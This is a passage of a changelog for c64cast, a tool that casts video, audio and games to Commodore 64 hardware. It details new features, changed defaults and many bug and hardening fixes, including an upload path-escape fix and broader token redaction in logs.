  smeared. `"auto"` (default) turns it on for video scenes at 0.8 and leaves it
  off elsewhere; `input_smoothing = 0` turns it off.

- **A video's `auto_fit` refits at each shot cut instead of keeping its
  opening's fit for the whole video.** A stretch made for a dark or flat
  opening no longer blows out the bright shots after it. Cuts are found in the
  frames already decoded ahead of display, so the new fit lands on the cut
  frame. `[color].auto_fit_shots` (default `true`) turns this off.
  `[color].auto_fit_shot_max_rise` (default `1.0`) caps how far a shot may
  strengthen the opening's contrast and saturation. At 1.0 a cut can only
  relax the fit, which reduced cell shimmer on every clip measured. Raise it to
  let dark shots punch harder, at the cost of more shimmer on grainy footage.
  `[color].auto_fit_shot_relax` (default `0.5`) sets how far a shot's fit
  moves from the opening's toward its own: 0 keeps the opening's fit, 1 takes
  the shot's.

- **Play a launched game from a MIDI pad.** A new `[midi_control]` action,
  `joystick`, holds a joystick direction or the fire button (`input`, on
  `port` 1 or 2) for as long as its note is down. It drives the program a
  `launcher` scene is running. It uses the keyboard and joystick input that
  Ultimate 64 firmware **3.15** added. Older firmware, the C64 Ultimate on
  1.1.0, the Ultimate II+ and the TeensyROM drop the input, with a log line
  saying why. `scripts/diags/rest_input_probe.py` checks typing and joystick
  input on a real machine.

- **c64cast runs on Python 3.15.** It is tested on 3.15 alongside 3.12–3.14.

- **`scripts/diags/hw_lock.py` runs a command while holding a per-user lock on
  one rig**, so the shells and agents one user account runs against a rig take
  turns on the U64's single-connection DMA service and the capture device instead of
  breaking each other's runs. It waits, says on stderr who holds the lock, then
  execs the command, so the exit code and Ctrl-C are the command's own.
  `--device` keys the lock on a URL's host, so a second rig does not wait on the
  first. POSIX only.

- **`scripts/diags/vdc_bit_soak.py` tracks lost VDC bits on a C128 back to the
  VRAM data line they were lost on**, through a TeensyROM+. It blits full
  80-column frames (or, with `--mixed`, five before/after patterns), reads video
  RAM back, and counts each wrong bit by data line and by what the bit held
  before. A fault confined to one line points at one VRAM chip, its socket, or
  the VDC; swapping chips, then the VDC, narrows it down.

### Changed

- **The highest `[audio].sample_rate` the `$D418` DAC accepts is now about
  12.8 kHz on NTSC and 12.3 kHz on PAL, down from about 13.6 and 13.1 kHz.**
  A rate above 12864 Hz on NTSC or 12393 Hz on PAL is refused at load, and
  `--doctor` reports it. At the old ceiling about 1 % of samples played twice
  and skipped the next: when a badline stretched the interrupt handler, the
  next interrupt could arrive before the previous sample was stored. The
  12 kHz default is unchanged.

- A command frame could be silently dropped from either console WebSocket.
  Both push loops wrapped `receive_json()` in `asyncio.wait_for`, which
  *cancels* the receive every 0.35 s — and a frame delivered in the same
  event-loop turn as the timeout is popped off the queue and then thrown
  `CancelledError`, so it was consumed and never acted on, with `except
  TimeoutError: continue` making the loss invisible. A pad tap or a
  `{"session": "stop"}` on a host that owns live hardware simply did
  nothing. The receive is now a long-lived task that survives a timeout.

- A config-resolution failure (`_resolve_configs`, covering `load_master`,
  `merge_cli`, `quickcast.build_config` and `connect.parse_connection_uri`)
  logged only `str(e)` with no traceback, even under `-v` — a genuine
  internal defect anywhere in that tree was indistinguishable from a user
  typo and left oncall to bisect by hand. A `log.debug(..., exc_info=True)`
  now runs right before the existing `log.error`, so `-v` recovers the
  traceback; the exception types caught there are unchanged (still broad
  `ValueError`/`RuntimeError`, since legitimate config validation throughout
  `config.py` also raises plain `ValueError` and narrowing the catch would
  misclassify those as unhandled). The connection target resolved on the
  config-driven run path is now also logged at INFO with its source
  (`-u/--url` or `$C64CAST_URL`), so an env-var override can no longer
  silently repoint a run whose operator is reading a TOML that names a
  different host.

- **A silent generative scene on a bitmap display now caps at half the system
  rate (30 NTSC / 25 PAL), like every other frame-pushing scene.**
  `audio_source = "none"` and `"listen"` were the only always-fresh bitmap
  scenes with no frame cap at all, pushing a full ~9-10 KB frame every tick at
  60/50. Both skipped the cap on the reasoning that they drive no DAC — but the
  muted bitmap cap was never about audio; it is host-DMA tear, which a silent
  generator causes exactly as much of as a loud one, and which is why the WLED
  pixel sink (no audio whatsoever) and SID-sourced generative scenes have
  always capped. Char displays are unaffected, and an explicit `target_fps`
  still wins. Animation on those scenes is half as smooth and should tear
  visibly less.

- An `OSError` from any of the appliance setup form's three writes escaped as
  a bare `500` with no body, to an admin whose only interface to the box
  *is* that form. It now answers with the path that could not be written and
  the OS's own reason, and says that setup is still pending so a retry can
  recover. The token is also written *after* the connection now: it used to
  go first, so a failure writing `settings.toml` left the host's credential
  already replaced by one the `500` never handed back.

- **`[audio].dac_bitmap_tempo_hires` and `dac_bitmap_tempo_mhires` now default
  to the value measured for the connected hardware** rather than a fixed 0.89 /
  0.88. Those are still what an Ultimate 64 and a TeensyROM writing unsliced
  get; a TeensyROM+ whose writes are locked to the sample player gets 1.0, and
  one slicing without the lock gets 0.97, since their sample players lose no
  or far fewer interrupts and would otherwise play bitmap video fast. A
  value you set yourself still wins.

- `AudioStreamer.stats()` renames `late_worst_s` to `late_worst_window_s` and
  adds `running`. Every other counter in that snapshot is cumulative for the
  run, while this one is cleared on each health log line, so the key now says
  which it is. (Public only to the Python API, which carries no stability
  promise at `0.x`; nothing in the CLI or config surface changes.)

- **Bitmap scenes with a text overlay use REU staging again.** Under
  `[video].use_reu_staged = "auto"`, a `hires` or `mhires` scene carrying a
  text overlay (clock, marquee, callsign, …) now takes the REU bank-swap like
  any other bitmap scene, instead of the host-DMA page flip. Text stays crisp
  on it. `[video].double_buffer = "auto"` correspondingly turns on only on a
  backend with no REU (the TeensyROM).

- **Bitmap video with `$D418` DAC audio now plays at real time whatever it
  shows.** With `[audio].dac_bitmap_tempo_hires` / `_mhires` unset, the scene
  starts from the figure for your hardware and, a few seconds in, follows how
  fast its audio actually plays. A fixed figure played busy mhires video about
  10% slow and mostly still clips fast. A value you set stays fixed.

- **`--calibrate-dac` measures an ARMSID or ARM2SID in 6581 mode.** It used to
  measure the chip in whatever model it was left in, so the table you got
  depended on the menu or the last tune played. The chip is switched to 6581
  for the measurement and put back into its own model when the run ends, on
  a failure or Ctrl+C too. This works on an Ultimate 64 and on a TeensyROM+.
  A run that plays through the table switches the chip to 6581 for the length
  of the run, as before. A table you measured earlier in 8580 mode still plays
  in 8580 mode.

- **`--calibrate-dac` no longer records from the system default input.**
  Without `--audio-device`, it used to take the first input whose name looked
  like a capture device, else the system default input — on a laptop the
  microphone, so the run measured room noise for about a minute and then
  failed. It now records from the one audio input named like the connected
  HDMI capture device, which it finds with the `camera` extra. When it cannot
  single one out, it stops before touching the machine, lists the inputs, and
  asks for `--audio-device`. An `--audio-device` name that matches no input, or
  more than one, now stops the run too, instead of falling back to the default
  input (#568).

- `--calibrate-dac` opened the backend before the try/finally that closes
  it, so `hw_provision.resolve_system` — which talks to the machine to
  settle `system = "auto"` — raising on an unreachable/unresponsive C64
  abandoned the backend's persistent DMA socket; the U64 DMA service is
  single-connection and blocks new sockets for seconds after an unclean
  close, so the operator's very next attempt failed too, looking like an
  unrelated problem. The resolve call now runs inside the same try/finally
  that already closes the backend.

- `char_rom.py`'s load path (`_read_glyphs`, behind every `load_glyphs`
  call) only length-checked a resolved charset, while `install_data` ran the
  full structural `verify()` — so a stale hand-copied file, a wrong file at
  a configured `charset_path`, or any other 2 KB file at a resolved path
  rendered garbage glyphs with no diagnostic, and (since `ensure_installed`
  treated any non-`None` `resolve()` as "already have one") permanently
  suppressed the auto-dump that would have fixed it. The load path now runs
  the same `verify()`, falling back to the builtin font with a warning
  naming the reason; `ensure_installed`'s gate now requires that resolved
  file to actually verify before it counts as "nothing to do". A configured
  `charset_path` that doesn't exist at all was also silently absorbed by
  `resolve()`'s fall-through with no record anywhere despite the module's
  own docstring promising "a warning from the caller" — `_read_glyphs` now
  logs one, naming the configured path and what it fell back to.
  `video.framebuffer.Framebuffer`'s own duplicate pre-check for exactly this
  case is removed now that every caller gets the same diagnostic centrally.
  Also fixed: an inverted verification-rationale docstring (an all-`$00`/
  all-`$FF` buffer *fails* the reverse-video complement check outright; the
  `$20`-blank/`$01`-not-blank pair is what catches a buffer whose halves
  complement *by construction*, which the complement check cannot see
  anything wrong with) and a British "synthesises" in the module docstring.
  New/updated cases in `tests/test_char_rom.py` and `tests/test_framebuffer.py`.

- `[color]` defaults are lighter: `dither_strength` drops from 0.5 to 0.1 (less dither texture) and `auto_fit_strength` from 1.0 to 0.9. A config that wants the old look sets those two values explicitly. `motion_smoothing` changed too; see its own entry.

- Config field metadata corrections, all of which render into `--describe`, the
  committed JSON Schema, the annotated example TOML and the web console:
  `applies_to` now means scene types and nothing else (three `[color]` flicker
  fields were passing *display-mode* names and two `[ultimate64]` fields a
  *backend* name through the same key, which the first generic consumer would
  have read as "matches no scene type"; those five say it in their help
  instead, and a test pins the vocabulary); `[[scenes]].overlays` declares the
  types that accept one, so `--describe scene:launcher`, the wizard and the
  console stop offering a key the loader hard-rejects;
  `[midi_control].cc_map`'s help builds its `action` list from the constant
  the loader validates against, having fallen four actions behind it
  (`tempo_tap`, `clip_launch`, `fx_toggle`, `osd.position`);
  `[audio].sampler_sample_rate`'s help pointed at a 6.25 MHz reference clock
  the code no longer divides by, contradicting its own sibling field and the
  shipped default; `[[performance.clips]]`' help states the five defaults that
  previously existed only inside the validator (`quantize` defaults to the
  bar, not to the `"off"` its help listed first); `[web].viewer_token`'s help
  says what the read-only tier can actually see; three more C64-color fields
  declare the `c64color` vocabulary so the console offers swatches instead of
  a blind text box; and two comments pointing at `config.resolve_*` resolvers
  that live in `scene_factory` are requalified.

- `config_serialize.py`: `_emit_table_array`'s `annotate` parameter was
  never read in its body, so `[[color.hue_corrections]]`/`[[scenes.overlays]]`/
  `[[scenes.color.hue_corrections]]` blocks got no per-param help comments
  even when the caller asked for them — the parameter is dropped rather
  than wired up, since nothing needed it. The four hardcoded
  `if sd.name == "color"`/`"performance"` branches inside `_emit_section`
  deciding which field renders as a `[[...]]` block are now one
  `_SECTION_TABLE_ARRAYS` lookup — which caught a real, independent gap in
  the same class while adding the drift test the fix calls for:
  `[midi_control] cc_map` (`list[dict[...]]`, and documented as
  `[[midi_control.cc_map]]` in its own help text) was falling through to
  `_fmt_value` and rendering as an inline array of inline tables; it now
  routes through the same block emitter. `_emit_scene` iterated only the
  fields `introspect` lists for a scene's current `type`, so a field the
  type doesn't claim but that carries a non-default value anyway (set
  while the scene was a different type, or by a structured edit) was
  silently dropped on every re-serialize — `load` never enforces
  `applies_to`, so this broke `load(dumps(cfg)) == cfg`, the module's own
  contract; such a field is now emitted alongside the type's own. A scene
  color override of exactly `{"hue_corrections": []}` serialized to a bare
  `[scenes.color]` header with nothing under it, reloading as `{}` — an
  empty override is still an authored key on the scene's sparse dict, so it
  now round-trips as an explicit `hue_corrections = []`. `SECRET_FIELDS`
  gained the `[web]`/`[control]` token pairs (see the config_store entry
  above) — it governs `dumps()`, `describe()`'s form and
  `_editable_fields()`, not `config_store.read()`'s raw text (documented on
  `SECRET_FIELDS` itself).

- `ConsoleLibrary._load` (`console_library.py`) iterated
  `raw.get("favorites", [])`/`raw.get("recents", [])` unguarded —
  `dict.get`'s default only applies when the key is *absent*, so a foreign
  or half-written `console.json` containing `{"favorites": null}` (or a bare
  string or number) raised `TypeError` straight out of `as_dict`,
  contradicting the documented "a missing, corrupt, or wrong-shaped file
  reads as an empty library" contract and taking `GET /api/library` down
  with a 500 instead of self-healing. Both containers are now type-checked
  as lists before iterating.

- **Amber stays orange after a per-shot fit brightens it.** On mhires and mcm,
  `[color].dark_tone_taper` now fades the green lift out up to a brighter
  level, so saturated amber that `[color].auto_fit_shots` lifts into the
  mid-tones no longer tips green. Bright honey and sand tones keep the lift.

- **`--doctor` and `-v` name the firmware build.** On an Ultimate, doctor's
  CONNECTIVITY section gains a `<system> (device)` row naming the machine and
  its firmware; from firmware 3.15a it reads, for example,
  `Ultimate 64-II B95B01 (firmware 3.15a build dddd29b2, FPGA 125, core 1.50)`, and the connect-time `connected device:`
  log line carries the same build hash at `-v`. Every run's connect line now
  shows the core version too. Older firmware and the C64 Ultimate leave out
  what they do not report.

- `--doctor` now states when several ensemble systems authenticate with one
  shared `[ultimate64].dma_password`, naming the systems it reached. Unlike
  `url`, `dma_password` cascades from the master, which is deliberate — the
  alternative copies the same secret into every per-system file, and the master
  is the one place the serializer already refuses to write it — but it is
  invisible from any single config file, so an operator reading only a
  per-system TOML could not see where the password came from. Reported at `ok`
  level, grouped by value so two systems that each named their own different
  password are not described as sharing one, and never quoting the password.

- `--doctor` rebuilt its merged `LoadResult` field-by-field, which silently
  dropped `master_web` (added after this code was written) instead of
  carrying it forward — latent today (nothing in `doctor.py` reads it yet)
  but one new web-related check away from validating the wrong object on
  every ensemble config. Now built with `dataclasses.replace(loaded,
  cfgs=cfgs)`, so a future `LoadResult` field can't be forgotten the same way.

- `--dump-char-rom`'s teardown swallowed a reset failure entirely
  (`contextlib.suppress(Exception)`) even though the reset exists so the
  machine "isn't left parked wherever the dump stub ran" — the one outcome
  worth knowing was exactly what got hidden, at every verbosity, while the
  success message still printed. It now logs a warning naming the failure
  instead. `be.close()` in the same `finally` was unprotected, so a close
  failure on the unresponsive-machine path (the case most likely to hit one)
  replaced the deliberate `return 3`/`return 4` with a traceback; it is now
  guarded the same way.

- `hw/c64.py`'s `cpu_clock`/`frame_rate`/`kernal_cia1_latch` silently treated
  any system string other than exactly `"NTSC"` as PAL — including the
  unresolved `"auto"` config default (which `config.SYSTEM_CHOICES`
  explicitly allows) and any typo or trailing whitespace — giving every
  clock-derived constant (CIA latch, NMI safety band, SID PLAY rate) the
  wrong standard's numbers with zero diagnostic; `hw/api.py` already
  hand-guarded one call site against exactly this. They now accept only
  `"NTSC"`/`"PAL"` (case-insensitive, whitespace-tolerant, matching every
  other consumer's own `.upper()` convention) and raise `ValueError`
  otherwise. `scene_factory.validate_nmi_sample_rate` and
  `doctor._validate_audio_nmi_rate` both run before hardware opens (so
  `[ultimate64].system` can still be the unresolved `"auto"` there) and now
  resolve it to NTSC first, matching that field's own documented fallback
  and `hw_provision.resolve_system`'s convention, instead of reaching the
  PAL branch by accident. `actual_rate_for_latch` now raises on a negative
  latch instead of a bare `ZeroDivisionError` on `latch == -1`. Two register
  annotations were also corrected (`VIC_BANK_0.BITMAP`'s `$D018` bitmap
  nibble is `8`, not `4`; `CPU.PORT_IO_OUT` = `$34` has CHAREN, bit 2, still
  set — LORAM=HIRAM=0 is what maps RAM instead of ROM/I/O), and
  `RASTER_VBLANK_LINE`'s comment no longer calls line 248 the start of
  vblank (it is the first line past the last badline — a narrower property
  that breaks if YSCROLL or the row count changes; vblank itself is lines
  ~300+ on PAL, ~13-40 on NTSC). New `tests/test_c64.py` pins the
  system-string handling and the two negative/zero-rate guards.

- `MachineSettingsIsolation` (test helper) now redirects `$C64CAST_DATA_DIR`
  alongside `$C64CAST_SETTINGS`, so a test module that opts into it cannot read
  or write the real `~/.local/share/c64cast/` either. Its name always read
  broader than it was.

- `make_backend` (`backend.py`) and `resolve_system` (`hw_provision.py`)
  compared `[ultimate64].system` to `"NTSC"`/`"auto"` without normalizing
  case, while every other consumer of the field (`resolve_host_sid_model`,
  `c64.py`, `scene_factory.py`, `music_features.py`) does — nothing at
  config load enforces the canonical spelling, so `system = "ntsc"` used to
  reach `make_backend` intact and pace an NTSC machine at the PAL 50 fps
  with no diagnostic. `BufferedWriteBackend.write_memory` never incremented
  `stats["bytes"]` (only `write_memory_file` did), so every `write_regs`
  register push — the per-frame VIC/`$D418` traffic — was invisible in the
  byte counter the architecture doc's throughput figures are derived from.
  A write listener that failed on every write (a full disk, a stale preview
  widget) logged a full traceback per write, up to the write rate; it now
  follows the same 1st/10th/50th/200th ladder `_emit`'s failure path already
  uses. `BACKENDS`'s comment overclaimed that it "maps the token to its
  base profile" — it's a bare tuple consumed only by the CLI's `--help`
  choices; the real dispatch is `make_backend`'s own `if`/`elif` chain, now
  documented as such. `write_region`'s docstring now states the 16-bit
  address bound it was already relying on callers to honor.

- **mcm keeps dark amber brown and dark navy blue too.** `[color].dark_tone_taper`
  now applies to `mcm` as well as `mhires`, so its default green lift fades out
  on dark, colorful warm and navy pixels. Set it to `false` for the previous
  look.

- `MediaStore.destination` (`media_store.py`) reported a kind whose
  configured directory doesn't exist yet with the same "not configured on
  this host" message as a kind nobody ever named for upload — sending an
  operator looking for a TOML setting that was already correct, since the
  host *is* configured and only the directory is missing. The two cases are
  now distinguished in the refusal message. Separately, `MediaRoot.writable`
  silently disagreeing with `_write_roots` — reachable only if a future
  refactor resolved read-only roots before write roots — is now an assertion
  in `resolve_root` rather than an invariant that depended on `__init__`'s
  two loops staying in this order with nothing to say so if they didn't.

- `MediaStore.index`'s `q`-filtered search (`media_store.py`) applied its
  needle match *before* the `MAX_FILES` display cap so a search could reach
  media a plain listing had already truncated away — but that also meant a
  query matching nothing never tripped `truncated`, so it walked every
  configured root to `MAX_DEPTH` in full (resolving every kind-matching file
  along the way) with no way for the response to say the scan was unbounded;
  a search against a host rooted at `~` or an HVSC mirror could stall the
  console on one trivial `GET /api/media?q=` while it's also encoding video
  for a running show. `index` now also counts every candidate it visits
  against a new `_MAX_SCAN` ceiling (independent of `MAX_FILES`, an order of
  magnitude above it) and sets `truncated` once that trips.

- `MediaStore.receive`'s upload commit (`media_store.py`) had three related
  gaps. A failed `flush()`/`fsync()` (disk full) left the abort handler's own
  `file.close()` re-raising the same `OSError` a second time before
  `os.unlink` ever ran, orphaning the up-to-512-MB `.part` file the module's
  own docstring promises never survives a failure. Separately, `_unique_name`'s
  `-2`/`-3` collision suffix could lengthen an already-at-the-cap name past
  the filesystem's own limit, and an embedded NUL byte passed every
  structural check (`Path.exists()` silently swallows the `ValueError` a NUL
  raises) — both then died inside `os.replace` as an untyped
  `OSError`/`ValueError` that no caller's `MediaStoreError` mapping could
  classify, turning a name the store meant to refuse into an unhandled 500
  after the whole body had already been streamed. And `destination()`'s
  docstring promised a jail re-check against the joined path that no caller
  actually ran; on Windows — a first-class target per `paths.py`'s
  `os.name == "nt"` branches — that's exploitable outright, since
  `PureWindowsPath('D:/media') / 'C:evil.prg'` discards the left operand
  entirely, landing a drive-relative name wherever the process happened to
  be on that drive. `receive` now suppresses `OSError` from its own cleanup
  so it can never replace the failure that triggered it, and re-checks
  `directory / final_name` against the root before `os.replace`;
  `_unique_name` now rejects a `-2`/`-3` candidate that would cross
  `_MAX_NAME_BYTES` itself (`MediaNameRejected`, before `os.replace` ever
  sees it) rather than leaving that to a raw, host-dependent `ENAMETOOLONG`,
  and `_reject_unless_bare_filename` refuses a drive-relative name
  (`ntpath.splitdrive`) and an embedded NUL outright. A commit-time
  `OSError`/`ValueError` that isn't one of those refusals (a full disk mid-
  `os.replace`, say) is still wrapped as `MediaStoreError`. Every aborted or
  committed upload is now logged — `%r`, not `%s`, since the name comes
  straight from an untrusted upload — where before this module's one
  long-running, network-reachable write left no trace of a failure anywhere
  in `--log-file`.

- **mhires keeps dark amber brown and dark navy blue.** The default green
  lift in `[color].channel_boost` now fades out on dark, colorful warm and
  navy pixels, so dark amber no longer turns green and navy floors no longer
  speckle gray. Bright tones, teal and cyan keep the full boost. Set
  `[color].dark_tone_taper = false` for the previous look.

- `_midi.open_input_port`'s only guard against a missing `midi` extra was a
  bare `assert mido is not None`, stripped entirely under `python -O` and
  otherwise surfacing as `AttributeError: 'NoneType' object has no attribute
  'get_input_names'` — a message naming nothing about the extra a caller
  forgot to check. It now raises `RuntimeError` naming the install command,
  matching the contract every other precondition on this shared resolver
  already documents. New `tests/test_midi.py`.

- One stray WebSocket frame tore down the console's only state feed: a text
  frame that is not JSON raises `JSONDecodeError` and a *binary* frame
  raises `KeyError`, neither of which is a disconnect, so both fell through
  to a blanket `except Exception: log.debug(...)` — the socket closed and
  the browser reconnected into the same failure, with nothing in the log at
  default verbosity. Unparseable frames are now ignored and the loop
  survives; an abrupt transport close stays at debug and everything else is
  logged at `exception`, since a socket nobody asked to close is not a debug
  detail.

- `PollThread` (`_pollthread.py`) could resurrect a worker it had just
  abandoned: `stop()` joined with a bounded `join_timeout` (0.5 s default)
  and then unconditionally cleared `self._thread` even when the join timed
  out and the target was still running (e.g. `RssOverlay`/`WeatherOverlay`'s
  `requests.get(timeout=5.0)` outliving it on a slow feed). A later `start()`
  then saw `is_running() == False`, called `self._stop.clear()` — which the
  still-running worker reads through the same shared `Event` — and spawned a
  second thread on top of the first, un-stopped. `stop()` now keeps the
  thread reference on a timed-out join (logging a warning) instead of
  discarding it, so `is_running()` stays truthful and a `start()` in that
  window waits for the abandoned worker to exit instead of running a second
  one beside it. Separately, an unhandled exception from a target used to
  end the thread via `threading.excepthook`, which prints straight to raw
  stderr and bypasses `--log-file`/`SessionLogBuffer` entirely — `_run` now
  catches it and calls `log.exception`, stopping the loop the same way as
  before but leaving a record in both durable sinks. `__init__`'s single
  `Callable` annotation also hid that periodic and manual mode want
  incompatible target signatures (`() -> None` vs. `(Event) -> None`); it
  now `@overload`s two constructor shapes so a wrong-arity target is a type
  error at the call site, with no change to any of the 21 consumer call
  sites. New `tests/test_pollthread.py` cases pin the abandon-then-queue
  sequence and the exception-to-logging path.

- `record_recent` capped its list at `MAX_RECENTS`, but `set_favorite`
  (`console_library.py`) had no equivalent — a client holding the write
  token could loop distinct refs and grow `console.json` (read-modify-
  written whole, on every call, and served back to every browser and phone
  pointed at the host) without bound. Favorites are now capped at a new
  `MAX_FAVORITES`, and both `set_favorite` and `record_recent` reject a ref
  over 512 bytes. Separately, an empty ref used to be accepted, appended,
  and returned, only to be silently dropped by `_load`'s own filter on the
  very next read — both methods now treat a falsy ref as a no-op, so the
  return value never disagrees with what's actually persisted.

- `_redact.py`'s pattern matched only a literal `token=` immediately followed
  by the value — the shape of today's console login-URL log line, but not
  `token = "…"` (spaces, as a TOML/config rendering would produce), `"token":
  "…"` (JSON), or an `Authorization: Bearer …` header, any of which could put
  the console's admin token into `--log-file` or a viewer's `SessionLogBuffer`
  tail in a future rendering with no test catching it. The pattern now covers
  `token`/`password`/`secret`/`api[_-]key` with `=` or `:`, quoted or not,
  plus a `Bearer <value>` alternative.

- `register_web_routes`' `library`/`media` parameters defaulted to `None` and
  constructed real stores on demand, which resolve into the data directory
  and write there — a caller who forgot one got a component quietly writing
  under `~/.local/share/c64cast` instead of a `TypeError`. Both are now
  required, built once where `run_daemon` builds the config store.

- `--save-settings` could raise `ConnectionURIError` (a `ValueError`) straight
  out of `cli.main()` as an uncaught traceback on a bad `-u` target, instead
  of the exit-2 usage error `connect.py`'s own docstring promises — it is
  dispatched before `_resolve_configs`' try/except, and had no guard of its
  own. All of `main()`'s config-free terminal commands (`--save-settings`,
  `--install-char-rom`, `--check-for-updates`, `--upgrade`, `--motd-line`,
  `--reset-setup`) are now dispatched through one table wrapped in the same
  `ValueError`/`RuntimeError` → exit 2 mapping `_resolve_configs` already
  had, so a new command can't forget it. Separately, if an existing
  `settings.toml` already carries a hand-written `[ultimate64].dma_password`,
  `--save-settings` can never re-write it (secrets are suppressed on save) —
  which used to mean the very next `--save-settings` silently dropped it on
  the merge; it now warns at save time instead. `--save-settings --help`
  also stopped listing `-D/--audio-device`, which it has always persisted;
  the whitelist that drives the help text, the "nothing to save" error, and
  the apply block is now one table (`cli_commands.SAVABLE_SETTINGS_FIELDS`)
  instead of three hand-copied lists that could (and did) drift.

- **Saving or clearing a loop slot no longer draws over the audience screen.**
  The transport engine's OSD line goes onto the C64's own output, so what
  belongs on it is transport *state* — `PAUSED`, `PLAY`, `SEEK 1:04`,
  `LOOP 1:04-1:31`, `REC ●`, and `LOOP 3` on a recall — all of which explain
  what the picture is visibly doing. `SAVED 3`, `3 CLEARED` and `NO LOOP`
  explained nothing on screen: they confirmed a control press and changed only
  a file on disk. They now go to the log, and the web console shows them
  properly — every state frame already carries the loop-slot list, so a slot
  filling or emptying is live feedback instead of a two-second flash. The MIDI
  and web surfaces stay identical, as they have been since Phase 2.

- `schema.py`: a `choices`-bearing union-typed field (`[ultimate64]
  sid_play_rate`, `str | float`) emitted a top-level `enum` alongside its
  `type: ["string", "number"]`, so the documented numeric form ("a number
  pins every vsync tune to that rate in Hz") failed schema validation in
  every editor pointed at the committed schema — `jsonschema.validate` on
  `50.0` raised `50.0 is not one of ['auto', 'off']`. Choices on a union
  now constrain only the string branch via `anyOf`, leaving the other
  branch(es) unconstrained. `_field_schema`'s `name` parameter, passed at
  every call site and never read in the body, is removed.

- `--serve`'s body is a loop around one build-and-pump cycle rather than a
  single ~140-line function that also installed signal handlers, resolved
  credentials, decided whether to open the setup window, printed three
  banners, autostarted and owned the shutdown ordering. No behavior change
  beyond the fixes above; each of those decisions is now separately testable,
  which is what the setup-window and shutdown-order regressions needed.

- `silence_native_stderr` (`_native_io.py`) had two independent descriptor
  leaks on its own failure paths (`saved = os.dup(2)` sat outside its `try`,
  so a failing `os.open(os.devnull, ...)` leaked it; `os.close(devnull)` sat
  after `os.dup2(devnull, 2)` inside the `try`, so a failing `dup2` leaked
  `devnull`), and no mutex or nesting depth around its dup/dup2/close
  sequence on the process-global fd 2 — two overlapping (non-nested) callers
  (reachable in practice: `video._ensure_pyav` is a lazily-triggered entrant
  from playlist worker threads, one per system in an ensemble) left the
  second caller's `os.dup(2)` capturing the first caller's `/dev/null`
  redirect as its own "saved" fd, so whichever exited last pinned the
  process's real stderr to `/dev/null` permanently. A module-level depth
  counter behind a lock now makes the redirect reentrant across both nesting
  and overlap (only the outermost enter/exit touches fd 2), and both
  descriptors are released on every failure path. New `tests/test_native_io.py`
  — previously nothing imported this module at all — pins silencing,
  restoration, the overlapping-threads case, and a 200-cycle no-fd-growth
  check; it skips on Windows, where `os.set_blocking` (the fixture's way of
  draining fd 2's pipe without blocking) doesn't exist.

- `SocketDMAClient` (`socket_dma.py`): `flush()` re-raised a failed IDENTIFY
  round-trip (including a `TimeoutError`, an `OSError` subclass) without
  closing the socket, so the *next* command read that reply's stale length
  byte and payload as its own — permanently one reply behind on the sync
  barrier every REST runner call (`run_prg`/reset) depends on. Both
  handshake steps (`_authenticate_locked`, `_identify_locked`) sent their
  command before entering the try block that maps failures to
  `SocketDMAError`, so a peer that reset the connection mid-handshake let a
  raw `OSError` escape past `connect()`'s documented contract, skipping
  callers' cleanup (`session._open_backend`'s camera release,
  `doctor._probe_connectivity`'s "one dead system doesn't hide the others").
  `_recv_exact_locked` restarted its 2s socket timeout on every chunk
  instead of tracking one cumulative deadline, so a peer that dribbled a
  reply back one byte at a time could wedge the read (and the lock this
  client shares with `AudioStreamer`) far longer than `io_timeout`. A
  command payload over 65535 bytes raised a bare `struct.error` instead of
  `SocketDMAError`, escaping both the reconnect handling and the caller's
  documented error contract. `keyb()`'s docstring claimed the firmware
  clamps to the 10-byte kernal buffer; it doesn't (verified against
  socket_dma.cc) — a longer write reaches past $0277 into $0291 and beyond,
  so the bound is now enforced client-side. `vicstream_on`'s watchdog
  encoding rounded any `stop_after_s` under 2.5ms — and any negative
  value — onto the sentinel its own docstring defines as *unbounded*, the
  exact inverse of the request; sub-tick durations now round up to one
  tick and a negative duration raises. A rejected password kept being
  re-dialed and re-offered in cleartext on every subsequent write with no
  backoff; it's now sticky until an explicit `connect()`, and `close()` is
  now similarly terminal (a write after it raises instead of silently
  reopening a connection nobody owns). The retried command in
  `_send_with_reconnect` left the socket assigned when it also failed,
  risking a misframed next command; both that path and the transient-
  retry's own log line (previously an unconditional `WARNING`, duplicating
  what `backend.py`'s escalating failure ladder already reports on a
  sustained outage) are fixed. `latency_summary()`'s percentile index was
  one rank high for small windows (p95 printed identical to max at n=20).
  The device-supplied IDENTIFY string is now filtered to printable
  characters and capped at 64 bytes before being logged, closing off a
  hostile or misconfigured peer forging lines into `--log-file` output.

- **Bitmap video on a TeensyROM+ keeps its full frame rate with DAC audio.**
  While a TeensyROM+ locks its DMA slices to the sample store (the
  `[teensyrom].dma_slicing` default), a Hires or MultiHires scene now plays its
  `$D418` audio at 10 kHz instead of 12 kHz. The longer interrupt period lets
  each slice carry nearly twice the bytes, so a MultiHires video that dropped
  to about 14 fps at 12 kHz holds its full 20 fps; in a blind listening test
  the audio sounded no different. Character modes and every other machine
  stay at 12 kHz. `[audio].sample_rate` is now unset by default; setting it,
  or passing `--sample-rate`, fixes the rate for every scene as before.

- The `/perf` console page moved out of `perf_console.py` into a packaged
  `c64cast/control/perf_console.html`. No behavior change — the same bytes are
  served, read once at first request — but 650 lines of HTML/CSS/JS in a Python
  string had no syntax highlighting, no formatter, no linter, and no way to
  open in a browser while iterating on it. Deliberately not folded into the
  Node build that produces the Svelte console: being one self-contained
  document with no build step is what makes this the surface that works when
  the bundle was never built.

- The Programmer's Reference Guide lists each configuration section's fields in alphabetical order, so a field is easy to find without knowing where the source declares it.

- **The split scope's forced-fast-path warning is said once, not once per
  tune.** Configuring `persistence` or `scroll_columns` and then playing a
  multi-SID tune discards those modes — per-window scroll and echo are not
  built yet — and the log says so, which it should. But the sentence is fixed
  by the two knobs plus the chip count, so it is identical every time, while
  the reflow that triggers it is not a one-off: a playlist re-runs a scene each
  lap and the scope reflows per tune, so a 2SID-heavy playlist repeated the
  same warning indefinitely. It now warns the first time and leaves the
  repeats to `-v` for the rest of that scene's life, matching how the
  multi-SID downmix notice already behaves. A different scene still gets its
  own warning, since its user has not been told.

- The TeensyROM+ transport (`teensyrom_dma.py`/`teensyrom_api.py`):
  `_settle_after_launch` read `self.tr.transport` directly after
  `launch_file()` had already released `TRClient`'s lock, unsynchronized
  against the keyboard/menu poller's concurrent `read_memory` calls on the
  same link — exactly the window the documented, still-open launcher-upload
  race lives in. It now goes through a new locked `TRClient.
  drain_after_command`, and the class docstring is scoped to state plainly
  that the per-command lock doesn't cover this asynchronous post-ack
  chatter. `delete_file`/`post_file`/`launch_file` raised a bare
